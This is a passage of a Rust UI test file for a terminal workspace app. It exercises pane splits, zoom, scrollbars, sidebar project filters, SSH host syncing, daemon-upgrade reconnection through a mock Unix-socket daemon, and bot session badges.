    });
    cx.simulate_event(gpui::MouseUpEvent {
        position: center,
        button: MouseButton::Left,
        modifiers: Modifiers::default(),
        click_count: 2,
    });
    cx.run_until_parked();
    let PaneTree::Split { ratio, .. } = layout_of(&view, cx).active_tab().root else {
        panic!("expected split root");
    };
    assert!((ratio - 0.5).abs() < 0.001, "ratio {ratio}");

    cx.simulate_keystrokes("cmd-shift-w");
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());
    assert!(cx.debug_bounds("pane-card-stage").is_none());
    let surface = cx.debug_bounds("terminal-surface").unwrap();
    let empty = cx.debug_bounds("empty-workspace").unwrap();
    assert_eq!(empty, surface);

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.role = WindowRole::Floating;
            s.layout.new_tab();
            cx.notify();
        });
    });
    cx.run_until_parked();
    let fp = layout_of(&view, cx).active_tab().focused;
    assert!(cx.debug_bounds("pane-card-stage").is_none());
    assert!(card_bounds(cx, fp, "active").is_none());
}

#[gpui::test]
fn new_single_pane_tab_inherits_measured_full_tab_grid_without_affecting_splits(
    cx: &mut TestAppContext,
) {
    cx.update(gpui_component::init);
    let view = cx.new(|cx| Shell::new(None, cx));
    view.update(cx, |s, cx| {
        let pane0 = s.layout.active_tab().focused;
        assert_eq!(s.initial_pane_grid(pane0), None);
        s.live.insert(pane0, Live::new(Task::ready(())));
        s.schedule_fit(pane0, (132, 43), cx);
        assert_eq!(s.initial_pane_grid(pane0), Some((132, 43)));

        // Switching to a newly opened tab drops the previous tab's `live` entry before `spawn_pane` runs.
        s.layout.new_tab();
        s.live.clear();
        let pane1 = s.layout.active_tab().focused;
        assert_eq!(s.initial_pane_grid(pane1), Some((132, 43)));

        // Split panes do not occupy the full tab and must not inherit or overwrite `full_tab_grid`.
        s.layout.split(Axis::Horizontal);
        let split_pane = s.layout.active_tab().focused;
        assert_eq!(s.initial_pane_grid(pane1), None);
        assert_eq!(s.initial_pane_grid(split_pane), None);
        s.schedule_fit(split_pane, (65, 43), cx);

        s.layout.new_tab();
        let pane2 = s.layout.active_tab().focused;
        assert_eq!(s.initial_pane_grid(pane2), Some((132, 43)));
    });
}

#[gpui::test]
fn choose_folder_and_clone_completion_select_added_project_when_filter_active(
    cx: &mut TestAppContext,
) {
    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }

    let base = std::env::temp_dir().join(format!("krill-shell-add-proj-{}", std::process::id()));
    std::fs::remove_dir_all(&base).ok();
    let repo_existing = base.join("existing");
    let repo_added = base.join("added");
    let parent = base.join("parent");
    let repo_cloned = parent.join("cloned");
    std::fs::create_dir_all(repo_existing.join(".git")).unwrap();
    std::fs::create_dir_all(repo_added.join(".git")).unwrap();
    std::fs::create_dir_all(&parent).unwrap();
    let canon_existing = std::fs::canonicalize(&repo_existing).unwrap();
    let canon_added = std::fs::canonicalize(&repo_added).unwrap();

    let state = state_path("add-project-filter");
    let (view, cx) = open(cx, state.clone());
    view.update(cx, |s, cx| {
        let initial_snapshot = sidebar::Snapshot {
            sessions: Vec::new(),
            trees: BTreeMap::from([(canon_existing.clone(), vec![canon_existing.clone()])]),
        };
        s.sidebar.update(cx, |sb, cx| {
            sb.connect_source(Arc::new(Memory(initial_snapshot)), cx);
            sb.toggle_repo_filter(canon_existing.clone(), cx);
        });
    });
    cx.run_until_parked();

    // 1. Opening a folder via choose_folder automatically selects it in the active project filter.
    view.update(cx, |_, cx| Shell::choose_folder(cx));
    assert!(cx.did_prompt_for_paths());
    cx.simulate_path_prompt_response(|_| Some(vec![repo_added.clone()]));
    cx.run_until_parked();

    view.read_with(cx, |s, cx| {
        let sb = s.sidebar.read(cx);
        assert!(sb.options().filters.is_repo_selected(&canon_existing));
        assert!(sb.options().filters.is_repo_selected(&canon_added));
        assert_eq!(sb.selected_worktree(), Some(canon_added.as_path()));
        assert!(
            sb.visible_workspaces()
                .iter()
                .any(|(_, host, path)| host.is_local() && path == &canon_added),
            "added project must be visible in sidebar rows: {:?}",
            sb.visible_workspaces()
        );
    });

    // 2. Completing a git init / clone project tab also adds it to the active project filter.
    std::fs::create_dir_all(repo_cloned.join(".git")).unwrap();
    let canon_cloned = std::fs::canonicalize(&repo_cloned).unwrap();
    view.update(cx, |s, cx| {
        s.sidebar.update(cx, |sb, cx| {
            sb.reveal_host_filter(&krill_app_core::hosts::HostId::Local, cx);
        });
        s.new_local_project_tab(
            &parent,
            folder::init_program(
                folder::TargetOs::local(),
                repo_cloned.as_os_str().as_bytes(),
            ),
            cx,
        );
        let pane = s.layout.focused().unwrap();
        s.layout.set_session(pane, krill_proto::SessionId(77));
        let completed_snapshot = sidebar::Snapshot {
            sessions: vec![sidebar::Session {
                id: krill_proto::SessionId(77),
                status: krill_proto::control::AgentStatus::UNKNOWN,
                worktree: None,
                cwd: Some(canon_cloned.clone()),
                account: None,
            }],
            trees: BTreeMap::from([
                (canon_existing.clone(), vec![canon_existing.clone()]),
                (canon_added.clone(), vec![canon_added.clone()]),
                (canon_cloned.clone(), vec![canon_cloned.clone()]),
            ]),
        };
        s.sidebar.update(cx, |sb, cx| {
            sb.connect_source(Arc::new(Memory(completed_snapshot)), cx);
        });
    });
    cx.run_until_parked();

    view.read_with(cx, |s, cx| {
        let sb = s.sidebar.read(cx);
        assert!(sb.options().filters.is_repo_selected(&canon_cloned));
        assert_eq!(sb.selected_worktree(), Some(canon_cloned.as_path()));
        assert!(
            sb.visible_workspaces()
                .iter()
                .any(|(_, host, path)| host.is_local() && path == &canon_cloned),
            "cloned/created project must be visible in sidebar rows: {:?}",
            sb.visible_workspaces()
        );
    });

    std::fs::remove_dir_all(&base).ok();
    if let Some(dir) = state.parent() {
        std::fs::remove_dir_all(dir).ok();
    }
}

#[gpui::test]
fn link_host_poll_skips_unchanged_ssh_and_syncs_on_status_transition(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("link-host-churn"));
    let spec = krill_hosts::RemoteHostSpec {
        id: "studio".into(),
        label: "Studio".into(),
        address: "owen@studio.local".into(),
        port: None,
        identity_file: None,
        remote_socket: Some("/tmp/krilld.sock".into()),
    };

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.ssh_hosts = vec![krill_app_core::ssh_hosts::SshHost {
                id: spec.id.clone(),
                label: spec.label.clone(),
                destination: spec.address.clone(),
                port: None,
                identity_file: None,
                remote_socket: spec.remote_socket.clone(),
                imported: false,
                copy_id_first: false,
            }];
            s.sync_hosts(cx);
        });
    });
    cx.run_until_parked();

    let mut last_info: Option<Vec<(String, Option<krill_hosts::HostConnectionInfo>)>> = None;
    let sync_after_init = view.read_with(cx, |s, _| s.host_sync_count);

    // Repeating unchanged link registrations + unchanged SSH statuses must not trigger sync_hosts.
    for _ in 0..5 {
        cx.update(|_, cx| {
            view.update(cx, |s, cx| {
                let statuses = s.host_manager.statuses();
                let info: Vec<_> = statuses
                    .iter()
                    .map(|(sp, _)| (sp.id.clone(), s.host_manager.connection_info(&sp.id)))
                    .collect();
                s.apply_link_host_poll(Some(Vec::new()), &statuses, &info, &mut last_info, cx);
            });
        });
        cx.run_until_parked();
        assert_eq!(
            view.read_with(cx, |s, _| s.host_sync_count),
            sync_after_init,
            "unchanged host state must not trigger 1s sync_hosts churn"
        );
    }

    // When SSH host status changes in HostManager (e.g. Disconnected -> Connected), sync_hosts runs.
    let updated_statuses = vec![(spec.clone(), krill_app_core::hosts::HostStatus::Connected)];
    let updated_info = vec![(
        spec.id.clone(),
        Some(krill_hosts::HostConnectionInfo {
            status: krill_app_core::hosts::HostStatus::Connected,
            detail: None,
            error: None,
        }),
    )];
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.apply_link_host_poll(
                Some(Vec::new()),
                &updated_statuses,
                &updated_info,
                &mut last_info,
                cx,
            );
        });
    });
    cx.run_until_parked();
    assert_eq!(
        view.read_with(cx, |s, _| s.host_sync_count),
        sync_after_init + 1,
        "SSH status transition must still trigger sync_hosts promptly"
    );
}

#[test]
fn rebind_after_daemon_upgrade_reconnects_before_wait_responsive() {
    use krill_proto::daemon::{HolderStatus, Paths, pong, wait_responsive};
    use krill_proto::ipc::{self, ClientRole, ServerHello};
    use std::io::Write as _;
    use std::os::unix::net::UnixListener;
    use std::sync::{
        Arc,
        atomic::{AtomicBool, Ordering},
    };

    struct MockDaemon {
        stop: Arc<AtomicBool>,
        worker: Option<std::thread::JoinHandle<()>>,
    }

    impl MockDaemon {
        fn spawn(socket_path: &std::path::Path, hello: ServerHello) -> Self {
            std::fs::remove_file(socket_path).ok();
            let listener = UnixListener::bind(socket_path).unwrap();
            listener.set_nonblocking(true).unwrap();
            let stop = Arc::new(AtomicBool::new(false));
            let stop_flag = Arc::clone(&stop);
            let worker = std::thread::spawn(move || {
                let mut clients = Vec::new();
                while !stop_flag.load(Ordering::Acquire) {
                    match listener.accept() {
                        Ok((mut stream, _)) => {
                            let hello = hello.clone();
                            let client_stop = Arc::clone(&stop_flag);
                            clients.push(std::thread::spawn(move || {
                                stream.set_nonblocking(false).ok();
                                stream
                                    .set_read_timeout(Some(Duration::from_millis(50)))
                                    .ok();
                                if stream.write_all(&hello.encode().unwrap()).is_err() {
                                    return;
                                }
                                // ClientHello (+ watch HolderStatus::Linked) + optional Ping(s) until stopped or client closes.
                                while !client_stop.load(Ordering::Acquire) {
                                    match ipc::read_frame(&mut stream) {
                                        Ok(Some((kind, body))) => {
                                            if let Ok(client) =
                                                ipc::ClientHello::decode(kind, &body)
                                            {
                                                if client.features
                                                    & krill_proto::daemon::FEAT_HOLDER_WATCH
                                                    != 0
                                                    && hello.features
                                                        & krill_proto::daemon::FEAT_HOLDER_WATCH
                                                        != 0
                                                {
                                                    stream
                                                        .write_all(
                                                            &HolderStatus::Linked.encode().unwrap(),
                                                        )
                                                        .ok();
                                                }
                                            } else if let Ok(nonce) =
                                                daemon::ping_nonce(kind, &body)
                                            {
                                                stream.write_all(&pong(nonce).unwrap()).ok();
                                                stream
                                                    .write_all(
                                                        &HolderStatus::Orphan.encode().unwrap(),
                                                    )
                                                    .ok();
                                            }
                                        }
                                        Err(e)
                                            if matches!(
                                                e.kind(),
                                                std::io::ErrorKind::WouldBlock
                                                    | std::io::ErrorKind::TimedOut
                                            ) => {}
                                        Ok(None) | Err(_) => break,
                                    }
                                }
                            }));
                        }
                        Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                            std::thread::sleep(Duration::from_millis(5));
                        }
                        Err(_) => break,
                    }
                }
                drop(listener);
                for client in clients {
                    client.join().ok();
                }
            });
            Self {
                stop,
                worker: Some(worker),
            }
        }
    }

    impl Drop for MockDaemon {
        fn drop(&mut self) {
            self.stop.store(true, Ordering::Release);
            if let Some(worker) = self.worker.take() {
                worker.join().ok();
            }
        }
    }

    let root = std::env::temp_dir().join(format!("krill-rebind-upgrade-{}", std::process::id()));
    std::fs::remove_dir_all(&root).ok();
    std::fs::create_dir_all(&root).unwrap();
    let socket_path = root.join("krilld.sock");
    let paths = Paths {
        socket: socket_path.clone(),
        holder: root.join("krill-holder"),
        krilld: root.join("krilld"),
    };
    let target = krill_app_core::hosts::HostTarget::local(paths);
    let hello = daemon::heartbeat_hello(ClientRole::App, "krill-app-test");

    // 1. Old daemon accepts initial connection and then stops during upgrade.
    let mut old_daemon = Some(MockDaemon::spawn(
        &socket_path,
        ServerHello {
            proto_min: ipc::PROTO_MIN,
            proto_max: ipc::PROTO_MAX,
            features: ipc::FEATURES,
            build: "0.1.0".into(),
            instance_id: 1,
        },
    ));
    let conn = target.connect(&hello).unwrap();
    assert_eq!(conn.server.instance_id, 1);

    // 2. Upgrade swaps the daemon socket to instance_id 2 before returning.
    let mut new_daemon = None;
    let rebound = rebind_after_daemon_upgrade_with(&target, &hello, conn, |_, _| {
        old_daemon.take();
        let new_hello = ServerHello {
            proto_min: ipc::PROTO_MIN,
            proto_max: ipc::PROTO_MAX,
            features: ipc::FEATURES,
            build: krill_proto::build_id().into(),
            instance_id: 2,
        };
        new_daemon = Some(MockDaemon::spawn(&socket_path, new_hello.clone()));
        Ok(Some(new_hello))
    });

    assert_eq!(
        rebound.server.instance_id, 2,
        "must rebind to new daemon before entering heartbeat loop"
    );
    let features = rebound.negotiated.features;
    let mut stream = rebound.stream;
    wait_responsive(&mut stream, features)
        .expect("heartbeat on rebound post-upgrade daemon stream must succeed cleanly");
    drop(stream);
    drop(new_daemon);

    // 3. Concurrent upgrade: `conn` saw old build ("0.1.0"), then `upgrade` saw NotNewer (`Ok(None)`).
    let mut racing_old = Some(MockDaemon::spawn(
        &socket_path,
        ServerHello {
            proto_min: ipc::PROTO_MIN,
            proto_max: ipc::PROTO_MAX,
            features: ipc::FEATURES,
            build: "0.1.0".into(),
            instance_id: 10,
        },
    ));
    let racing_conn = target.connect(&hello).unwrap();
    let mut racing_new = None;
    let rebound_concurrent =
        rebind_after_daemon_upgrade_with(&target, &hello, racing_conn, |_, _| {
            racing_old.take();
            let new_hello = ServerHello {
                proto_min: ipc::PROTO_MIN,
                proto_max: ipc::PROTO_MAX,
                features: ipc::FEATURES,
                build: krill_proto::build_id().into(),
                instance_id: 11,
            };
            racing_new = Some(MockDaemon::spawn(&socket_path, new_hello));
            Ok(None)
        });
    assert_eq!(rebound_concurrent.server.instance_id, 11);
    drop(rebound_concurrent);
    drop(racing_new);

    // 4. Up-to-date daemon with Ok(None) keeps the existing connection without reconnecting.
    let current_daemon = MockDaemon::spawn(
        &socket_path,
        ServerHello {
            proto_min: ipc::PROTO_MIN,
            proto_max: ipc::PROTO_MAX,
            features: ipc::FEATURES,
            build: krill_proto::build_id().into(),
            instance_id: 4,
        },
    );
    let current_conn = target.connect(&hello).unwrap();
    let kept = rebind_after_daemon_upgrade_with(&target, &hello, current_conn, |_, _| Ok(None));
    assert_eq!(kept.server.instance_id, 4);
    drop(kept);
    drop(current_daemon);
    std::fs::remove_dir_all(&root).ok();
}

#[gpui::test]
fn bots_open_session_sets_chat_view_and_tab_sidebar_identity(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("bots-tab-identity"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));

    let bot_id = krill_proto::bots::BotId::new("bot-pr").unwrap();
    let mut bot_cfg =
        krill_proto::bots::BotConfig::new(bot_id, "PR Bot", "claude", 1_700_000_000_000).unwrap();
    bot_cfg.emoji = Some("🤖".to_owned());
    bot_cfg.avatar_color = Some("#22c55e".to_owned());
    let meta = krill_bots_ui::bots::BotSessionMeta::from_bot(&bot_cfg);

    let bot_sid = SessionId(707);
    let session = krill_app_core::sidebar::Session {
        id: bot_sid,
        status: krill_proto::control::AgentStatus {
            state: krill_proto::control::AgentState::Done,
            agent: "claude".to_owned(),
            ..krill_proto::control::AgentStatus::UNKNOWN
        },
        worktree: None,
        cwd: None,
        account: None,
    };

    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            shell.sidebar.update(cx, |sb, cx| {
                sb.register_bot_session(
                    krill_app_core::hosts::HostId::Local,
                    bot_sid,
                    meta.clone(),
                    cx,
                );
                let (label, _) =
                    sb.session_label_on(&krill_app_core::hosts::HostId::Local, &session);
                assert!(
                    label.contains("PR Bot"),
                    "sidebar session label should include bot name, got {label:?}"
                );
            });
            shell.open_session_on(krill_app_core::hosts::HostId::Local, bot_sid, cx);
            if let Some(pane) = shell.layout.focused() {
                shell.set_pane_chat_view(pane, true, cx);
            }
        });
    });
    cx.run_until_parked();

    cx.update(|_, cx| {
        let shell = view.read(cx);
        let pane = shell.layout.focused().unwrap();
        assert_eq!(shell.layout.session(pane), Some(bot_sid));
        assert_eq!(
            shell.layout.chat_view(pane),
            Some(true),
            "opening bot session must activate chat view"
        );
    });
    assert!(cx.debug_bounds("tab-bot-1").is_some());
    assert!(cx.debug_bounds("tab-bot-color-1").is_some());
}

#[gpui::test]
fn bots_deferred_open_session_during_layout_loading_preserves_chat_view(cx: &mut TestAppContext) {
    let path = state_path("bots-deferred-open");
    let saved = Layout::default();
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    saved.save(&path).unwrap();

    let state_dir = path.parent().map(std::path::Path::to_path_buf);
    cx.update(|cx| {
        gpui_component::init(cx);
        bind_keys(cx);
        krill_app_core::settings::init_at(state_dir, cx);
    });

    let bot_sid = SessionId(808);
    let (view, cx) = cx.add_window_view(|_, cx| {
        let mut shell = Shell::new(Some(path.clone()), cx);
        assert!(shell.layout_loading);
        shell.open_session_on(krill_app_core::hosts::HostId::Local, bot_sid, cx);
        shell.restore_session_chat = true;
        shell
    });
    cx.run_until_parked();
    view.update(cx, |s, _| s.flush_layout());

    cx.update(|_, cx| {
        let shell = view.read(cx);
        assert!(!shell.layout_loading);
        let pane = shell.layout.focused().unwrap();
        assert_eq!(shell.layout.session(pane), Some(bot_sid));
        assert_eq!(
            shell.layout.chat_view(pane),
            Some(true),
            "deferred OpenSession during layout_loading must preserve chat view"
        );
    });
}

#[gpui::test]
fn bots_link_up_refreshes_attention_badge_and_sidebar_sessions(cx: &mut TestAppContext) {
    use krill_proto::bots::{
        BotAccessRequest, BotAccessRequestStatus, BotConfig, BotId, BotItem, BotItemStatus,
        BotRpcRequest, BotRpcResponse, BotSessionSummary, ExternalSource,
    };

    let (view, cx) = open(cx, state_path("bots-link-up-badge"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    assert!(cx.debug_bounds("bot-row-bot-badge").is_none());

    let bot_id = BotId::new("bot-badge").unwrap();
    let mut bot_cfg =
        BotConfig::new(bot_id.clone(), "Badge Bot", "claude", 1_700_000_000_000).unwrap();
    bot_cfg.emoji = Some("🔔".to_owned());
    bot_cfg.avatar_color = Some("#22c55e".to_owned());

    let bot_sid = SessionId(909);
    let rpc_calls = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let rpc_calls_cap = rpc_calls.clone();
    let extra_needs_you = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let extra_cap = extra_needs_you.clone();

    let mock_rpc: krill_bots_ui::bots::BotRpcCall = Arc::new(move |req| {
        rpc_calls_cap.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        match req {
            BotRpcRequest::ListItems { .. } => {
                let mut items = vec![
                    BotItem {
                        uid: "i-1".to_owned(),
                        number: 1,
                        owner_bot_id: bot_id.clone(),
                        title: "Approve deploy".to_owned(),
                        description: None,
                        done_means: None,
                        status: BotItemStatus::NeedsYou,
                        close_note: None,
                        links: Vec::new(),
                        events: Vec::new(),
                        snoozed_until_ms: None,
                        version: 1,
                        last_activity_at_ms: 1_700_000_000_000,
                        created_at_ms: 1_700_000_000_000,
                        updated_at_ms: 1_700_000_000_000,
                        closed_at_ms: None,
                        waiting_reason: None,
                        waiting_since_ms: None,
                    },
                    BotItem {
                        uid: "i-2".to_owned(),
                        number: 2,
                        owner_bot_id: bot_id.clone(),
                        title: "Completed check".to_owned(),
                        description: None,
                        done_means: None,
                        status: BotItemStatus::Done,
                        close_note: None,
                        links: Vec::new(),
                        events: Vec::new(),
                        snoozed_until_ms: None,
                        version: 1,
                        last_activity_at_ms: 1_700_000_000_000,
                        created_at_ms: 1_700_000_000_000,
                        updated_at_ms: 1_700_000_000_000,
                        closed_at_ms: None,
                        waiting_reason: None,
                        waiting_since_ms: None,
                    },
                ];
                if extra_cap.load(std::sync::atomic::Ordering::SeqCst) {
                    items.push(BotItem {
                        uid: "i-3".to_owned(),
                        number: 3,
                        owner_bot_id: bot_id.clone(),
                        title: "Second approval".to_owned(),
                        description: None,
                        done_means: None,
                        status: BotItemStatus::NeedsYou,
                        close_note: None,
                        links: Vec::new(),
                        events: Vec::new(),
                        snoozed_until_ms: None,
                        version: 1,
                        last_activity_at_ms: 1_700_000_000_000,
                        created_at_ms: 1_700_000_000_000,
                        updated_at_ms: 1_700_000_000_000,
                        closed_at_ms: None,
                        waiting_reason: None,
                        waiting_since_ms: None,
                    });
                }
                Ok(BotRpcResponse::Items(items))
            }
            BotRpcRequest::ListAccessRequests { .. } => {
                Ok(BotRpcResponse::AccessRequests(vec![BotAccessRequest {
                    token: "tok-1".to_owned(),
                    bot_id: bot_id.clone(),
                    source: ExternalSource::Telegram,
                    sender_id: "u1".to_owned(),
                    sender_name: "Bob".to_owned(),
                    channel_id: "c1".to_owned(),
                    status: BotAccessRequestStatus::Pending,
                    created_at: 1_700_000_000_000,
                    decided_at: None,
                }]))
            }
            BotRpcRequest::ListBots => Ok(BotRpcResponse::Bots(vec![bot_cfg.clone()])),
            BotRpcRequest::ListBotSessions { .. } => {
                Ok(BotRpcResponse::BotSessions(vec![BotSessionSummary {
                    session_id: bot_sid,
                    bot_id: bot_id.clone(),
                    link_id: None,
                    pid: 5150,
                    live: true,
                    working: false,
                    label: "Badge session".to_owned(),
                    created_at_ms: 1_700_000_000_000,
                    kind: krill_proto::bots::BotSessionKind::Home,
                    last_error: None,
                    last_message: None,
                    last_activity_at_ms: 0,
                    engine_mode: krill_proto::bots::BotEngineMode::Pty,
                    lifecycle: krill_proto::bots::BotSessionLifecycle::Live,
                    active_agent_id: None,
                    staged_agent_id: None,
                }]))
            }
            _ => Ok(BotRpcResponse::Ok),
        }
    });

    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            shell.bot_rpc_override = Some(mock_rpc);
            shell.set_link(Link::Up, cx);
        });
    });
    cx.run_until_parked();

    assert!(
        rpc_calls.load(std::sync::atomic::Ordering::SeqCst) >= 4,
        "set_link(Link::Up) must invoke bot badge/session RPCs"
    );
    assert!(cx.debug_bounds("bot-row-bot-badge").is_some());
    assert!(
        cx.debug_bounds("bot-chat-909").is_none(),
        "single-chat sidebar must not expand sub-chat rows under the bot"
    );
    cx.update(|_, cx| {
        let shell = view.read(cx);
        assert_eq!(shell.bots_attention_count, 2);
        assert_eq!(shell.sidebar_bots[0].attention, 2);
        let meta = shell
            .sidebar
            .read(cx)
            .bot_session_meta_on(&krill_app_core::hosts::HostId::Local, bot_sid)
            .expect("bot session metadata must populate on Link::Up");
        assert_eq!(meta.bot_name, "Badge Bot");
    });

    // Periodic refresh_bots_badge picks up newly arrived NeedsYou items while Link::Up.
    extra_needs_you.store(true, std::sync::atomic::Ordering::SeqCst);
    cx.update(|_, cx| {
        view.update(cx, Shell::refresh_bots_badge);
    });
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).bots_attention_count),
        3,
        "refresh_bots_badge must update bots_attention_count when background items arrive"
    );
}

#[gpui::test]
fn unfocused_pane_veil_covers_only_unfocused_split_panes(cx: &mut TestAppContext) {
    let dir = state_path("pane-veil");
    let state_dir = dir.parent().unwrap().to_path_buf();
    std::fs::create_dir_all(&state_dir).unwrap();
    std::fs::write(
        state_dir.join("settings.toml"),
        "unfocused_pane_veil = 0.35\n",
    )
    .unwrap();
    let (view, cx) = open(cx, dir);
    cx.update(|_, cx| krill_app_core::settings::init_at(Some(state_dir.clone()), cx));
    cx.run_until_parked();

    // Single pane never gets a veil.
    assert!(cx.debug_bounds("pane-veil-0").is_none());

    // Split into 2 panes: newly focused pane 1 has no veil; unfocused pane 0 has a veil.
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    assert_eq!(
        layout_of(&view, cx).focused(),
        Some(layout_of(&view, cx).visible()[1])
    );
    let p0 = layout_of(&view, cx).visible()[0];
    let p1 = layout_of(&view, cx).visible()[1];
    let veil0: &'static str = Box::leak(format!("pane-veil-{}", p0.get()).into_boxed_str());
    let veil1: &'static str = Box::leak(format!("pane-veil-{}", p1.get()).into_boxed_str());
    let veil0_bounds = cx
        .debug_bounds(veil0)
        .expect("unfocused split pane must show veil");
    assert!(
        cx.debug_bounds(veil1).is_none(),
        "focused split pane must not show veil"
    );

    // Clicking through the veil focuses pane 0 and moves the veil onto pane 1.
    cx.simulate_click(veil0_bounds.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).focused(), Some(p0));
    assert!(cx.debug_bounds(veil0).is_none());
    assert!(cx.debug_bounds(veil1).is_some());

    // Zooming hides sibling panes and shows no veil on the zoomed pane.
    cx.simulate_keystrokes("cmd-shift-enter");
    cx.run_until_parked();
    assert!(cx.debug_bounds(veil0).is_none());
    assert!(cx.debug_bounds(veil1).is_none());
    std::fs::remove_dir_all(&state_dir).ok();
}

#[gpui::test]
fn zoom_button_focuses_unfocused_pane_and_navigation_moves_zoom(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("zoom-focus-ergonomics"));
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let visible = layout_of(&view, cx).visible();
    let (left, right) = (visible[0], visible[1]);
    assert_eq!(layout_of(&view, cx).focused(), Some(right));

    // Hover the UNFOCUSED left pane's header and click its zoom button.
    let left_header: &'static str =
        Box::leak(format!("pane-header-{}", left.get()).into_boxed_str());
    let left_zoom: &'static str = Box::leak(format!("pane-zoom-{}", left.get()).into_boxed_str());
    let header_at = cx.debug_bounds(left_header).expect("left header").center();
    cx.simulate_mouse_move(header_at, None, Modifiers::default());
    cx.run_until_parked();
    let zoom_btn = cx
        .debug_bounds(left_zoom)
        .expect("zoom button revealed on hover")
        .center();
    cx.simulate_click(zoom_btn, Modifiers::default());
    cx.run_until_parked();

    assert_eq!(layout_of(&view, cx).zoomed_pane(), Some(left));
    assert_eq!(
        layout_of(&view, cx).focused(),
        Some(left),
        "zooming an unfocused pane must transfer focus to it"
    );

    // Navigating right while zoomed moves zoom to the right pane.
    cx.simulate_keystrokes("cmd-alt-shift-right");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).focused(), Some(right));
    assert_eq!(layout_of(&view, cx).zoomed_pane(), Some(right));

    // Cmd+W closes the currently visible zoomed pane (right), leaving left alive.
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).visible(), vec![left]);
    assert_eq!(layout_of(&view, cx).focused(), Some(left));
    assert_eq!(layout_of(&view, cx).zoomed_pane(), None);
}

#[gpui::test]
fn keyboard_resize_actions_move_split_divider_in_shell(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("keyboard-pane-resize"));
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let ratio_of = |view: &Entity<Shell>, cx: &mut VisualTestContext| -> f32 {
        let layout = layout_of(view, cx);
        let PaneTree::Split { ratio, .. } = layout.active_tab().root else {
            panic!("expected split");
        };
        ratio
    };
    let initial = ratio_of(&view, cx);
    cx.dispatch_action(ResizePaneRight);
    cx.run_until_parked();
    let grew = ratio_of(&view, cx);
    assert!(
        grew > initial,
        "ResizePaneRight must move divider right: {initial} -> {grew}"
    );

    cx.dispatch_action(ResizePaneLeft);
    cx.dispatch_action(ResizePaneLeft);
    cx.run_until_parked();
    let shrank = ratio_of(&view, cx);
    assert!(
        shrank < initial,
        "ResizePaneLeft must move divider left: {initial} -> {shrank}"
    );
}

#[test]
fn scrollbar_math_visibility_and_scroll_speed_multiplier() {
    // Hidden on alt screen, narrow panes (< 5 cols), or empty scrollback.
    assert!(!should_show_scrollbar(true, 80, 100, 10, false));
    assert!(!should_show_scrollbar(false, 4, 100, 10, false));
    assert!(should_show_scrollbar(false, 5, 100, 10, false));
    assert!(!should_show_scrollbar(false, 80, 0, 0, false));
    assert!(!should_show_scrollbar(false, 80, 100, 0, false));
    assert!(should_show_scrollbar(false, 80, 100, 0, true));

    // Geometry: 20 viewport lines + 80 scrollback = 100 total -> 0.2 thumb ratio.
    let g_bottom = scrollbar_geometry(20, 80, 0).unwrap();
    assert!((g_bottom.thumb_ratio - 0.2).abs() < 1e-5);
    assert!((g_bottom.top_ratio - 0.8).abs() < 1e-5);
    let g_top = scrollbar_geometry(20, 80, 80).unwrap();
    assert!((g_top.top_ratio - 0.0).abs() < 1e-5);
    let g_mid = scrollbar_geometry(20, 80, 40).unwrap();
    assert!((g_mid.top_ratio - 0.4).abs() < 1e-5);

    // Drag offset mapping: top clamps to fetched, bottom clamps to 0, middle maps cleanly.
    assert_eq!(scrollbar_offset_for_y(0.0, 10.0, 200.0, 0.2, 0.0, 80), 80);
    assert_eq!(scrollbar_offset_for_y(500.0, 10.0, 200.0, 0.2, 0.0, 80), 0);
    // Track 10..210, thumb 40px, travel 160px -> thumb_top 80px (pointer_y = 90 with grab 0) -> offset 40.
    assert_eq!(scrollbar_offset_for_y(90.0, 10.0, 200.0, 0.2, 0.0, 80), 40);

    // Wheel scroll speed scales linearly and clamps to 0.25..=5.0.
    let base = wheel_scroll_delta(10.0, false, 1.0);
    let fast = wheel_scroll_delta(10.0, false, 2.0);
    let clamped = wheel_scroll_delta(10.0, false, 99.0);
    assert!((fast - base * 2.0).abs() < 1e-4);
    assert!((clamped - base * 5.0).abs() < 1e-4);
}

#[gpui::test]
fn draggable_scrollbar_drags_smoothly_and_hides_on_alt_screen_and_narrow_panes(
    cx: &mut TestAppContext,
) {
    use krill_proto::control::Cold;
    use krill_proto::screen::{Cell, Op};
    use std::os::unix::net::UnixStream;

    fn row(text: &str) -> Vec<Cell> {
        text.chars()
            .map(|ch| Cell {
                ch,
                ..Cell::default()
            })
            .collect()
    }

    let (view, cx) = open(cx, state_path("scrollbar-drag"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    let history: Vec<_> = (0..100).map(|i| row(&format!("line-{i}"))).collect();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(9), ours, cx);
            s.live
                .get_mut(&pane)
                .unwrap()
                .pane
                .show_cold(
                    krill_proto::SessionId(9),
                    Cold {
                        screen: vec![Op::Reset {
                            cols: 20,
                            lines: 10,
                        }],
                        history,
                    },
                )
                .unwrap();
